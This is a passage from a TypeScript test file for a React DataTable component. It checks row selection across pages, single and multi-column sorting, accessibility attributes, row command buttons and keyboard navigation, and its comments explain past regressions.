      expect(headerCheckbox).toHaveAttribute('aria-checked', 'true');
    });

    it('the header checkbox selects/deselects every row on the current page at once', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);
      fireEvent.click(screen.getByLabelText('Select all rows on this page'));
      for (let i = 1; i <= 10; i++) {
        expect(screen.getByLabelText(`Select row ${i}`)).toHaveAttribute('aria-checked', 'true');
      }

      fireEvent.click(screen.getByLabelText('Select all rows on this page'));
      for (let i = 1; i <= 10; i++) {
        expect(screen.getByLabelText(`Select row ${i}`)).toHaveAttribute('aria-checked', 'false');
      }
    });

    // The doc's own acceptance bar for this item: proves selection actually
    // persists across pages, not just that the feature was decided that way.
    it('persists selection across pages — selecting a row, changing page, then returning shows it still checked', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);

      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');

      fireEvent.click(screen.getByLabelText('Next page'));
      // "Select row 1" is a page-relative label (matching rowSubtheme's own
      // documented index convention), so it's reused here for a *different*
      // underlying record (page 2's first row, id 11) -- confirm that one
      // shows unchecked, proving selection tracks real row identity via
      // rowKey, not display position.
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'false');

      fireEvent.click(screen.getByLabelText('Previous page'));
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');
    });

    it('supports a controlled selectedKeys, calling onSelectionChange instead of managing its own state', () => {
      const onSelectionChange = vi.fn();
      const { rerender } = render(
        <DataTable
          data={testData}
          columns={testColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          selectable
          selectedKeys={['1']}
          onSelectionChange={onSelectionChange}
        />
      );
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');

      fireEvent.click(screen.getByLabelText('Select row 2'));
      expect(onSelectionChange).toHaveBeenCalledWith(['1', '2']);
      // Still only row 1 checked -- the parent hasn't re-rendered with the new selection yet.
      expect(screen.getByLabelText('Select row 2')).toHaveAttribute('aria-checked', 'false');

      rerender(
        <DataTable
          data={testData}
          columns={testColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          selectable
          selectedKeys={['1', '2']}
          onSelectionChange={onSelectionChange}
        />
      );
      expect(screen.getByLabelText('Select row 2')).toHaveAttribute('aria-checked', 'true');
    });

    it('emits datatable:selection_changed', () => {
      const changedFn = vi.fn();
      const unsub = aiBus.on('datatable:selection_changed', changedFn);
      render(<DataTable id="my-table" data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);
      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(changedFn).toHaveBeenLastCalledWith({ id: 'my-table', selectedKeys: ['1'] });
      unsub();
    });

    it('the bulk action bar is always mounted (visibility toggling, not mount/unmount) to avoid a real layout jump on the first selection', () => {
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          selectable
          renderBulkActions={keys => <button>{`Delete ${keys.length}`}</button>}
        />
      );
      // Always mounted -- see DataTable.tsx's own comment on why a
      // conditionally-mounted version caused a real, confirmed layout jump
      // (selecting row 1 pushed the whole table down by the bar's height).
      // `visibility: hidden` (not display: none) still reserves this div's
      // own box in the layout, so toggling it never moves anything else.
      // Found via the "0 selected" text's own immediate wrapper -- the
      // element visibility actually toggles on -- rather than a fixed DOM
      // position, which shifted once the bulk-action content moved into
      // the shared top toolbar's Center slot alongside search/density.
      const bulkBar = screen.getByText('0 selected').parentElement as HTMLElement;
      expect(bulkBar).toHaveStyle({ visibility: 'hidden' });

      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(bulkBar).toHaveStyle({ visibility: 'visible' });
      expect(screen.getByText('1 selected')).toBeInTheDocument();
      expect(screen.getByRole('button', { name: 'Delete 1' })).toBeInTheDocument();
    });
  });

  describe('regression: sortable headers were mouse-only with no aria-sort, and sortable defaulted to true', () => {
    // Headers had no tabIndex/onKeyDown, so a sortable column could only be
    // triggered by a mouse click, and every header (sortable or not) had
    // aria-sort: null regardless of state. Separately, every check used
    // `col.sortable !== false`, so an omitted `sortable` key (undefined)
    // evaluated true and sorted a column that never opted in — contradicting
    // the JSDoc's own `@default false`.
    const nonSortableColumns: Column<TestItem>[] = [
      { key: 'id', title: 'ID', sortable: true },
      { key: 'actions', title: 'Actions' }, // sortable omitted entirely
    ];

    it('does not treat an omitted sortable key as sortable', () => {
      const sortedFn = vi.fn();
      const unsub = aiBus.on('datatable:sorted', sortedFn);
      render(<DataTable data={testData} columns={nonSortableColumns} defaultPageSize={10} />);

      const actionsHeader = screen.getByText('Actions').closest('th')!;
      expect(actionsHeader).toHaveStyle({ cursor: 'default' });
      // tabindex="-1" is now expected here (not absent) -- issue #316's grid
      // keyboard navigation makes every header cell a roving-tabindex
      // target, sortable or not; "-1" means it's a valid target that isn't
      // the currently-focused one, which is the real assertion this test
      // still cares about (this cell never becomes independently
      // click/Enter-activatable the way a sortable header's own <button>
      // is).
      expect(actionsHeader).toHaveAttribute('tabindex', '-1');
      expect(actionsHeader).not.toHaveAttribute('aria-sort');

      fireEvent.click(actionsHeader);
      expect(sortedFn).not.toHaveBeenCalled();
      unsub();
    });

    it('exposes a sortable header as a real <button>, not just an aria-sort attribute on the <th>', () => {
      // Issue #263: relying on aria-sort alone (with the <th> itself
      // carrying tabIndex/onKeyDown) gives a screen reader a softer signal
      // than an explicit interactive element would. A real <button> inside
      // the <th> is announced as an actual button, and gets native
      // focusability plus Enter/Space activation for free from the
      // browser -- not something this component's own logic needs to wire
      // up or this test needs to simulate; jsdom doesn't replicate that
      // native default-action behavior for a raw keydown anyway. What this
      // component IS responsible for -- exposing a real button, and
      // driving aria-sort off a click -- is what's asserted here.
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      const idHeader = screen.getByText('ID').closest('th')!;
      const sortButton = screen.getByRole('button', { name: 'ID' });

      expect(idHeader).toContainElement(sortButton);
      expect(idHeader).toHaveAttribute('aria-sort', 'none');

      fireEvent.click(sortButton);
      expect(idHeader).toHaveAttribute('aria-sort', 'ascending');

      fireEvent.click(sortButton);
      expect(idHeader).toHaveAttribute('aria-sort', 'descending');
    });

    it('keeps the whole header cell clickable (button fills it) and hides the sort arrow from screen readers', () => {
      // Gemini review on the PR that introduced the sortable <button>
      // (#306) caught two real regressions jsdom's own layout-blind test
      // run above couldn't: (1) padding had stayed on the <th> instead of
      // moving to the <button>, so only the text/arrow -- not the padded
      // cell around it -- was actually clickable, a real click-target-size
      // regression from the plain <th> this replaced; (2) the ▲/▼
      // characters had no aria-hidden, so a screen reader announced them
      // literally ("black up-pointing triangle") on top of aria-sort
      // already conveying direction. jsdom has no layout engine (can't
      // assert the padding area is *visually* clickable), so this asserts
      // the structural fix instead: the button, not the <th>, carries the
      // real padding and stretches to fill the cell, and the arrow span is
      // hidden from assistive tech.
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      const idHeader = screen.getByText('ID').closest('th')!;
      const sortButton = screen.getByRole('button', { name: 'ID' });

      expect(idHeader).toHaveStyle({ padding: '0px' });
      expect(sortButton).toHaveStyle({ width: '100%', boxSizing: 'border-box' });

      fireEvent.click(sortButton);
      // 'span[aria-hidden]', not a bare 'span' -- the button's title is now
      // also wrapped in its own <span> (issue #542's header-truncation fix),
      // so an unscoped querySelector('span') would match that one first.
      const arrow = sortButton.querySelector('span[aria-hidden]')!;
      expect(arrow).toHaveAttribute('aria-hidden', 'true');
      expect(arrow).toHaveTextContent('▲');
    });

    // Regression test for issue #542: a sortable column's title used to
    // wrap to a 2nd line, by design, whenever a column was too narrow for
    // it -- inconsistent with every body <td> (which already truncates),
    // and fatal to defaultPageSize="auto"'s own single-line height
    // assumption once a title's wrap point turned out to depend on real
    // glyph widths that genuinely differ across platforms/fonts for
    // identical CSS (confirmed directly: the same title, at the same
    // column width, wrapped on a real CI Linux browser but not a local
    // Windows one). jsdom has no layout engine and can't prove text
    // actually stays on one line, but it CAN prove the CSS that makes
    // that true is actually present -- see e2e/datatable-column-resize.spec.ts
    // (or the density spec) for the real-browser confirmation this
    // structural check complements.
    it('truncates a sortable column\'s title with an ellipsis instead of letting it wrap to a 2nd line', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      const sortButton = screen.getByRole('button', { name: 'ID' });
      const titleSpan = sortButton.querySelector('span:not([aria-hidden])')!;
      expect(titleSpan).toHaveStyle({ whiteSpace: 'nowrap', overflow: 'hidden', textOverflow: 'ellipsis', minWidth: '0px' });
      expect(titleSpan).toHaveTextContent('ID');
    });
  });

  describe('compareValues (useTableSort internal comparator)', () => {
    // Regression test for a real Gemini-caught defect (PR #337):
    // `null === undefined` is false, but `== null` is true for both, so
    // the two single-sided nullish checks used to independently return 1
    // for BOTH orderings -- compareValues(null, undefined) AND
    // compareValues(undefined, null) -- violating the anticommutativity
    // (`compare(a,b) === -compare(b,a)`) Array.prototype.sort's own spec
    // relies on for predictable results. Tested directly against the
    // exported comparator rather than only indirectly through a full
    // <DataTable> render + real sort, since JS engines don't uniformly
    // reproduce an observable ordering difference from this exact class
    // of contradiction for a real render's small dataset -- the property
    // itself is what needs proving, not one possible symptom of breaking it.
    it('treats null and undefined as equivalent "absent" values -- compare(null, undefined) === -compare(undefined, null) === 0', () => {
      expect(compareValues(null, undefined, 'asc')).toBe(0);
      expect(compareValues(undefined, null, 'asc')).toBe(0);
      expect(compareValues(null, undefined, 'desc')).toBe(0);
      expect(compareValues(undefined, null, 'desc')).toBe(0);
    });

    it('still sorts a real value before either null or undefined, regardless of direction', () => {
      expect(compareValues(5, null, 'asc')).toBeLessThan(0);
      expect(compareValues(null, 5, 'asc')).toBeGreaterThan(0);
      expect(compareValues(5, undefined, 'desc')).toBeLessThan(0);
      expect(compareValues(undefined, 5, 'desc')).toBeGreaterThan(0);
    });
  });

  describe('multi-column sort (issue #337)', () => {
    interface RankedItem {
      id: number;
      group: string;
      score: number;
    }
    const rankedColumns: Column<RankedItem>[] = [
      { key: 'group', title: 'Group', sortable: true },
      { key: 'score', title: 'Score', sortable: true },
    ];
    const rankedData: RankedItem[] = [
      { id: 1, group: 'B', score: 20 },
      { id: 2, group: 'A', score: 30 },
      { id: 3, group: 'A', score: 10 },
      { id: 4, group: 'B', score: 5 },
    ];

    it('Shift-click adds a second column as a secondary sort, breaking ties in the primary', () => {
      render(<DataTable data={rankedData} columns={rankedColumns} defaultPageSize={10} rowKey={r => r.id} />);
      fireEvent.click(screen.getByText('Group')); // primary: group asc
      fireEvent.click(screen.getByText('Score'), { shiftKey: true }); // secondary: score asc

      const dataRows = screen.getAllByRole('row').slice(1);
      // Group A first (score asc within it: 10 then 30), then Group B (5 then 20).
      expect(dataRows.map(row => row.textContent)).toEqual(['A10', 'A30', 'B5', 'B20']);
    });

    it('Shift-click with nothing currently sorted just adds that column as the first sort priority', () => {
      render(<DataTable data={rankedData} columns={rankedColumns} defaultPageSize={10} />);
      fireEvent.click(screen.getByText('Score'), { shiftKey: true });
      expect(screen.getByText('Score').closest('th')).toHaveAttribute('aria-sort', 'ascending');
    });

    it('Shift-click cycles an already-sorted secondary column asc -> desc -> removed, leaving the primary untouched', () => {
      render(<DataTable data={rankedData} columns={rankedColumns} defaultPageSize={10} />);
      fireEvent.click(screen.getByText('Group')); // primary asc
      fireEvent.click(screen.getByText('Score'), { shiftKey: true }); // secondary asc
      const scoreHeader = screen.getByText('Score').closest('th')!;
      expect(scoreHeader).toHaveAttribute('aria-sort', 'ascending');

      fireEvent.click(screen.getByText('Score'), { shiftKey: true }); // secondary desc
      expect(scoreHeader).toHaveAttribute('aria-sort', 'descending');

      fireEvent.click(screen.getByText('Score'), { shiftKey: true }); // removed entirely
      expect(scoreHeader).toHaveAttribute('aria-sort', 'none');

      const groupHeader = screen.getByText('Group').closest('th')!;
      expect(groupHeader).toHaveAttribute('aria-sort', 'ascending');
    });

    it('a plain click while multi-sort is active replaces the whole sort with just that column', () => {
      render(<DataTable data={rankedData} columns={rankedColumns} defaultPageSize={10} />);
      fireEvent.click(screen.getByText('Group'));
      fireEvent.click(screen.getByText('Score'), { shiftKey: true });

      fireEvent.click(screen.getByText('Score')); // plain click, no shiftKey
      expect(screen.getByText('Group').closest('th')).toHaveAttribute('aria-sort', 'none');
      expect(screen.getByText('Score').closest('th')).toHaveAttribute('aria-sort', 'ascending');
    });

    it('shows a numbered priority badge only once a second column has actually joined the sort', () => {
      render(<DataTable data={rankedData} columns={rankedColumns} defaultPageSize={10} />);
      const groupHeader = screen.getByText('Group').closest('th')!;
      const scoreHeader = screen.getByText('Score').closest('th')!;

      fireEvent.click(screen.getByText('Group'));
      // Single sort -- exactly one aria-hidden span (the arrow), no badge.
      expect(groupHeader.querySelectorAll('span[aria-hidden="true"]')).toHaveLength(1);

      fireEvent.click(screen.getByText('Score'), { shiftKey: true });
      // Now two aria-hidden spans on each sorted header -- the arrow, and the priority badge.
      expect(groupHeader.querySelectorAll('span[aria-hidden="true"]')).toHaveLength(2);
      expect(groupHeader).toHaveTextContent('1');
      expect(scoreHeader.querySelectorAll('span[aria-hidden="true"]')).toHaveLength(2);
      expect(scoreHeader).toHaveTextContent('2');
    });

    // Regression test for a real Gemini-caught defect (PR #337): the
    // visual priority badge above is aria-hidden (correctly -- it's a
    // redundant visual aid once this accessible text exists), but nothing
    // else conveyed a column's sort PRIORITY to a screen reader at all --
    // aria-sort only ever announces THIS column's own ascending/descending
    // direction, never whether it's the primary or secondary sort key.
    it('exposes the sort priority to screen readers via visually-hidden text, not just the visual badge', () => {
      render(<DataTable data={rankedData} columns={rankedColumns} defaultPageSize={10} />);
      fireEvent.click(screen.getByText('Group'));
      fireEvent.click(screen.getByText('Score'), { shiftKey: true });

      expect(screen.getByRole('button', { name: /^Group/ })).toHaveAccessibleName('Group sort priority 1');
      expect(screen.getByRole('button', { name: /^Score/ })).toHaveAccessibleName('Score sort priority 2');
    });

    it('supports a controlled multi-column sortBy', () => {
      render(
        <DataTable
          data={rankedData}
          columns={rankedColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          sortBy={[
            { key: 'group', direction: 'asc' },
            { key: 'score', direction: 'asc' },
          ]}
        />
      );
      const dataRows = screen.getAllByRole('row').slice(1);
      expect(dataRows.map(row => row.textContent)).toEqual(['A10', 'A30', 'B5', 'B20']);
    });
  });

  describe('click-to-select, modifiers, single-select mode, hideSelectionColumn, and rowCommands (issue #329)', () => {
    it('a plain row click selects only that row, replacing any prior selection', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);
      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');

      fireEvent.click(screen.getByText('Item 2'));
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'false');
      expect(screen.getByLabelText('Select row 2')).toHaveAttribute('aria-checked', 'true');
    });

    it('Ctrl/Cmd-click toggles just that row, keeping the rest of the selection', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);
      fireEvent.click(screen.getByText('Item 1'));
      fireEvent.click(screen.getByText('Item 2'), { ctrlKey: true });
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');
      expect(screen.getByLabelText('Select row 2')).toHaveAttribute('aria-checked', 'true');

      // Ctrl-clicking an already-selected row toggles it OFF, leaving the other alone.
      fireEvent.click(screen.getByText('Item 1'), { metaKey: true });
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'false');
      expect(screen.getByLabelText('Select row 2')).toHaveAttribute('aria-checked', 'true');
    });

    it('Shift-click range-selects from the last acted-on row to the clicked one', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);
      fireEvent.click(screen.getByText('Item 2')); // anchor = row 2
      fireEvent.click(screen.getByText('Item 5'), { shiftKey: true });
      for (let i = 2; i <= 5; i++) {
        expect(screen.getByLabelText(`Select row ${i}`)).toHaveAttribute('aria-checked', 'true');
      }
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'false');
      expect(screen.getByLabelText('Select row 6')).toHaveAttribute('aria-checked', 'false');
    });

    // Regression test for a real Gemini-caught defect (PR #333): Shift-click
    // range-select used to REPLACE the whole selection outright, silently
    // discarding every other page's already-selected keys -- a direct
    // violation of this hook's own documented "selection persists across
    // pages" contract (see the "persists selection across pages" test
    // above, which covers the checkbox path this same guarantee already
    // had before Shift-click regressed it).
    it('Shift-click range-select on the current page does not discard a selection made on a different page', () => {
      const onSelectionChange = vi.fn();
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          selectable
          onSelectionChange={onSelectionChange}
        />
      );
      // Select row 11 (page 2's first row) via its checkbox, then return to page 1.
      fireEvent.click(screen.getByLabelText('Next page'));
      fireEvent.click(screen.getByLabelText('Select row 1')); // page-relative label -> id 11
      expect(onSelectionChange).toHaveBeenLastCalledWith(['11']);
      fireEvent.click(screen.getByLabelText('Previous page'));

      // Shift-click range-select entirely within page 1 -- the anchor is
      // set via Ctrl-click (an additive toggle), not a plain click, since a
      // plain click's own job is to REPLACE the whole selection with just
      // itself; using one here would clear page 2's row before the
      // Shift-click this test is actually about ever ran.
      fireEvent.click(screen.getByText('Item 2'), { ctrlKey: true });
      fireEvent.click(screen.getByText('Item 4'), { shiftKey: true });

      // Page 2's row 11 is still selected, alongside the new page-1 range.
      const calls = onSelectionChange.mock.calls;
      const lastCall = calls[calls.length - 1][0] as string[];
      expect(new Set(lastCall)).toEqual(new Set(['11', '2', '3', '4']));
    });

    it('disableRowClickSelection leaves row clicks alone -- only the checkbox changes selection', () => {
      const onRowClick = vi.fn();
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          selectable
          disableRowClickSelection
          onRowClick={onRowClick}
        />
      );
      fireEvent.click(screen.getByText('Item 1'));
      expect(onRowClick).toHaveBeenCalled();
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'false');

      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');
    });

    describe('selectionMode="single"', () => {
      it('renders a role="radio" indicator instead of a checkbox, with no "select all" header control', () => {
        render(
          <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable selectionMode="single" />
        );
        expect(screen.getByLabelText('Select row 1')).toHaveAttribute('role', 'radio');
        expect(screen.queryByLabelText('Select all rows on this page')).not.toBeInTheDocument();
      });

      it('selecting a row replaces the whole selection -- modifiers are ignored, and re-clicking the current choice keeps it selected', () => {
        render(
          <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable selectionMode="single" />
        );
        fireEvent.click(screen.getByText('Item 1'));
        expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');

        fireEvent.click(screen.getByText('Item 2'), { shiftKey: true }); // modifiers ignored in single mode
        expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'false');
        expect(screen.getByLabelText('Select row 2')).toHaveAttribute('aria-checked', 'true');

        // A real radio can't be unchecked by clicking the one that's already checked.
        fireEvent.click(screen.getByText('Item 2'));
        expect(screen.getByLabelText('Select row 2')).toHaveAttribute('aria-checked', 'true');
      });

      // Regression test for a real Gemini-caught defect (PR #333): the
      // header cell above the radio column renders no "select all" control
      // in single mode (correctly -- see the test above), but the <th>
      // itself still carries the grid-nav attributes that make it
      // focusable, and without a label an empty focusable cell announces
      // nothing useful to a screen reader.
      it('the empty "select all" header cell still has a real accessible name (no unlabeled focusable cell)', () => {
        const { container } = render(
          <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable selectionMode="single" />
        );
        const headerCell = container.querySelector('[data-ai-grid-row="0"][data-ai-grid-col="0"]') as HTMLElement;
        expect(headerCell.tagName).toBe('TH');
        expect(headerCell).toHaveAccessibleName('Row selection');
      });
    });

    it('hideSelectionColumn removes the visible checkbox/radio column, but selection still works via click, and aria-selected still marks the row', () => {
      render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable hideSelectionColumn />
      );
      expect(screen.queryByLabelText(/Select row/)).not.toBeInTheDocument();
      expect(screen.queryByLabelText('Select all rows on this page')).not.toBeInTheDocument();

      const row1 = screen.getByText('Item 1').closest('tr')!;
      expect(row1).toHaveAttribute('aria-selected', 'false');
      fireEvent.click(screen.getByText('Item 1'));
      expect(row1).toHaveAttribute('aria-selected', 'true');
    });

    it('Space toggles the currently-focused row\'s selection', () => {
      const { container } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />
      );
      const idHeader = container.querySelector('[data-ai-grid-row="0"][data-ai-grid-col="1"]') as HTMLElement;
      act(() => idHeader.focus());
      fireEvent.keyDown(idHeader, { key: 'ArrowDown' }); // move into row 1's ID cell
      const idCell = container.querySelector('[data-ai-grid-row="1"][data-ai-grid-col="1"]') as HTMLElement;
      expect(idCell).toHaveFocus();
      fireEvent.keyDown(idCell, { key: ' ' });
      expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'true');
    });

    // Issue #360: selection used to wash the whole row with a translucent
    // backgroundImage tint, layered on top of (but still visually muddying)
    // any custom rowSubtheme color. Replaced with a left indicator + inset
    // border (each cell's own boxShadow) so a selected row's OWN background
    // -- a zebra stripe, a rowSubtheme tint -- stays completely untouched.
    it("selecting a row leaves its own rowSubtheme background completely untouched, and adds the left-indicator boxShadow to its first cell instead", () => {
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          selectable
          rowSubtheme={r => (r.id === 1 ? 'error' : undefined)}
        />
      );
      const row1 = screen.getByText('Item 1').closest('tr') as HTMLElement;
      const firstCell = row1.querySelector('td') as HTMLElement; // the selection checkbox <td>
      expect(row1.style.backgroundColor).toBe('var(--ai-color-error-bg)');
      expect(firstCell.style.boxShadow).toBe('none');

      fireEvent.click(screen.getByLabelText('Select row 1'));

      // The row's own subtheme background is completely unchanged.
      expect(row1.style.backgroundColor).toBe('var(--ai-color-error-bg)');
      // The first cell (the selection <td>, always first when rendered)
      // now carries a left accent bar AND both top/bottom frame caps --
      // an isolated selected row with no selected neighbor gets a full
      // frame.
      expect(firstCell.style.boxShadow).toContain('0.25rem 0 0 0'); // left accent
      expect(firstCell.style.boxShadow).toContain('0 0.125rem 0 0'); // top cap
      expect(firstCell.style.boxShadow).toContain('0 -0.125rem 0 0'); // bottom cap
    });

    it('contiguous selected rows merge into one framed block: only the first row gets a top cap and only the last gets a bottom cap', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);

      // Select rows 1, 2, and 3 (contiguous) -- row 4 stays unselected.
      fireEvent.click(screen.getByLabelText('Select row 1'));
      fireEvent.click(screen.getByLabelText('Select row 2'));
      fireEvent.click(screen.getByLabelText('Select row 3'));

      const firstCellOf = (label: string) =>
        (screen.getByText(label).closest('tr') as HTMLElement).querySelector('td') as HTMLElement;

      const row1Shadow = firstCellOf('Item 1').style.boxShadow;
      const row2Shadow = firstCellOf('Item 2').style.boxShadow;
      const row3Shadow = firstCellOf('Item 3').style.boxShadow;
      const row4Shadow = firstCellOf('Item 4').style.boxShadow;

      // Row 1 (start of the run): top cap present, bottom cap absent --
      // merges seamlessly into row 2 below it.
      expect(row1Shadow).toContain('0 0.125rem 0 0');
      expect(row1Shadow).not.toContain('0 -0.125rem 0 0');

      // Row 2 (middle of the run): neither cap -- no divider between two
      // selected rows sitting next to each other.
      expect(row2Shadow).not.toContain('0 0.125rem 0 0');
      expect(row2Shadow).not.toContain('0 -0.125rem 0 0');

      // Row 3 (end of the run): bottom cap present, top cap absent.
      expect(row3Shadow).not.toContain('0 0.125rem 0 0');
      expect(row3Shadow).toContain('0 -0.125rem 0 0');

      // All three still carry the left accent bar, continuously.
      [row1Shadow, row2Shadow, row3Shadow].forEach(s => expect(s).toContain('0.25rem 0 0 0'));

      // Row 4 (unselected, adjacent to the run) has no selection shadow at all.
      expect(row4Shadow).toBe('none');
    });

    describe('rowCommands', () => {
      it('renders one button per visible command and emits datatable:row_command on click, without triggering row-click-selection', () => {
        const handler = vi.fn();
        const unsub = aiBus.on('datatable:row_command', handler);
        render(
          <DataTable
            id="cmd-table"
            data={testData}
            columns={testColumns}
            defaultPageSize={10}
            rowKey={r => r.id}
            selectable
            rowCommands={[
              { id: 'edit', label: 'Edit' },
              { id: 'delete', label: 'Delete' },
            ]}
          />
        );
        const row1 = screen.getByText('Item 1').closest('tr')!;
        fireEvent.click(row1.querySelector('[aria-label="Edit"]')!);
        expect(handler).toHaveBeenLastCalledWith({ id: 'cmd-table', command: 'edit', key: '1', index: 0 });
        // Clicking a command button doesn't also select the row.
        expect(screen.getByLabelText('Select row 1')).toHaveAttribute('aria-checked', 'false');
        unsub();
      });

      // Regression for issue #370: a row-command button (`all: 'unset'`,
      // so it starts with zero native button chrome) used to carry only
      // `ai-focus-ring` -- a real keyboard focus outline, but nothing to
      // signal a mouse user could click it at all (no hover background, no
      // :active feedback). `ai-btn` gives it the same systematic
      // hover-tint/:active-scale treatment every other icon button in the
      // toolkit already has.
      it('a row-command button carries ai-btn for real hover/active affordance, not just ai-focus-ring', () => {
        render(
          <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} rowCommands={[{ id: 'edit', label: 'Edit' }]} />
        );
        const editButton = screen.getByText('Item 1').closest('tr')!.querySelector('[aria-label="Edit"]')!;
        expect(editButton).toHaveClass('ai-btn', 'ai-focus-ring');
      });

      // Regression for a real, Gemini-caught defect on this same PR's first
      // pass: the fix above originally used inline `all: 'unset'` to strip
      // native button chrome. `all: 'unset'` is itself an INLINE
      // declaration, which beats any stylesheet rule that isn't
      // `!important` regardless of that rule's own specificity (a cascade
      // origin/importance rule, not a specificity contest) -- silently
      // resetting `transform` to `none` and killing `.ai-btn:active`'s own
      // press-down scale effect. Confirmed directly in a real
      // browser before fixing. The fix: explicit per-property resets
      // (border/background/padding/font), matching Carousel's/Select's own
      // established `ai-btn` pattern, never `all: 'unset'`.
      it('does not use inline all: "unset" -- it would silently defeat .ai-btn:active\'s non-!important transform', () => {
        render(
          <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} rowCommands={[{ id: 'edit', label: 'Edit' }]} />
        );
        const editButton = screen.getByText('Item 1').closest('tr')!.querySelector('[aria-label="Edit"]') as HTMLElement;
        expect(editButton.style.all).toBe('');
      });

      // Regression test for a real Gemini-caught defect (PR #333): a command
      // button's tabIndex used to default to the browser's own 0
      // (unconditionally tabbable), so a plain page Tab sweep (not this
      // grid's own arrow-key nav) stopped at every command button on every
      // visible row before it could ever leave the table. It must instead
      // follow the same roving-tabindex gating every other grid cell/widget
      // already uses.
      it('a command button is only Tab-reachable once its own row is the roving-tabindex target, not unconditionally', () => {
        const { container } = render(
          <DataTable
            data={testData}
            columns={testColumns}
            defaultPageSize={10}
            rowKey={r => r.id}
            rowCommands={[{ id: 'edit', label: 'Edit' }]}
          />
        );
        const row1Button = screen.getByText('Item 1').closest('tr')!.querySelector('[aria-label="Edit"]')!;
        const row2Button = screen.getByText('Item 2').closest('tr')!.querySelector('[aria-label="Edit"]')!;
        // Neither row is the roving-tabindex target yet -- both start non-tabbable.
        expect(row1Button).toHaveAttribute('tabindex', '-1');
        expect(row2Button).toHaveAttribute('tabindex', '-1');

        // Navigate to row 1's own actions cell (col 2: id=0, name=1, actions=2).
        const idHeader = container.querySelector('[data-ai-grid-row="0"][data-ai-grid-col="0"]') as HTMLElement;
        act(() => idHeader.focus());
        fireEvent.keyDown(idHeader, { key: 'End', ctrlKey: true }); // whole-grid End -> last row, last column
        expect(row1Button).not.toHaveFocus(); // Ctrl+End lands on the LAST row's actions cell, not row 1's

        const lastRowButton = container.querySelector('[data-ai-grid-row="10"][data-ai-grid-col="2"]') as HTMLElement;
        expect(lastRowButton).toHaveFocus();
        expect(lastRowButton).toHaveAttribute('tabindex', '0');
        // Every OTHER row's own command button, including row 1's, stays non-tabbable.
        expect(row1Button).toHaveAttribute('tabindex', '-1');
      });

      it('isVisible hides a specific command for a given row, not just disables it', () => {
        render(
          <DataTable
            data={testData}
            columns={testColumns}
            defaultPageSize={10}
            rowKey={r => r.id}
            rowCommands={[{ id: 'delete', label: 'Delete', isVisible: r => r.id !== 1 }]}
          />
        );
        const row1 = screen.getByText('Item 1').closest('tr')!;
        const row2 = screen.getByText('Item 2').closest('tr')!;
        expect(row1.querySelector('[aria-label="Delete"]')).toBeNull();
        expect(row2.querySelector('[aria-label="Delete"]')).not.toBeNull();
      });

      it('adds one column to aria-colcount for the actions column', () => {
        const { container, rerender } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
        expect(container.querySelector('table')).toHaveAttribute('aria-colcount', '2');

        rerender(
          <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowCommands={[{ id: 'x', label: 'X' }]} />
        );
        expect(container.querySelector('table')).toHaveAttribute('aria-colcount', '3');
      });
    });
  });

  describe('quick filter (issue #317)', () => {
    it('renders no search input by default', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      expect(screen.queryByRole('searchbox')).not.toBeInTheDocument();
    });

    it('renders a labeled search input when quickFilter is true', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} quickFilter />);
